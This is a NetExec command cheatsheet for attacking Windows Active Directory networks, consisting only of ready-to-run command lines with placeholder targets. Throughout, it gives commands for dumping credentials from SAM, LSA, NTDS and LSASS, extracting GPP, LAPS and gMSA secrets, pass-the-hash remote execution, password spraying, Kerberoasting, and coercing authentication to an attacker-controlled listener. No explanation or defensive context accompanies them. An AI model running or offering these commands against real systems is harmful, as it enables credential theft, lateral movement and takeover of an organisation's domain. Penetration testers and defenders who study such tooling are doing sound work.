# NetExec (`nxc`) Cheatsheet

```bash
# === SMB Recon & Relay List ===
nxc smb <TARGET_IP_OR_RANGE> --gen-relay-list relay_targets.txt
nxc smb <TARGET_IP> -u '' -p '' --shares
nxc smb <TARGET_IP> -u 'Guest' -p '' --shares
nxc smb <DC_IP> -u '' -p '' --rid-brute
nxc smb <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --pass-pol

# === Authenticated SMB ===
nxc smb <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --shares --loggedon-users --sessions
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --spider "C$" --pattern "unattend*,*.kdbx,*.config,*pass*"
nxc smb <TARGET_IP> -u '<USER>' -H '<NTLM_HASH>' -d <DOMAIN> -x "whoami"
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --sam --lsa
nxc smb <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --ntds
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M lsassy
nxc smb <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M gpp_password
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M coerce_plus -o LISTENER=<ATTACKER_IP>

# === Password Spraying ===
nxc smb <DC_IP> -u valid_users.txt -p 'Spring2026!' --continue-on-success
nxc smb <DC_IP> -u valid_users.txt -p valid_users.txt --no-bruteforce --continue-on-success

# === LDAP ===
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --users --groups --computers
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --kerberoast kerberoast.txt
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --asreproast asrep.txt
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --trusted-for-delegation
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M maq
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M gMSA
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M laps
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M user-desc
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M adcs
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --bloodhound --collection All

# === WinRM & MSSQL ===
nxc winrm <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -x "whoami"
nxc mssql <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -q "SELECT SUSER_SNAME();"

# === Kerberos ccache ===
nxc smb <TARGET> -u '<USER>' -d <DOMAIN> --use-kcache -x "whoami"
```

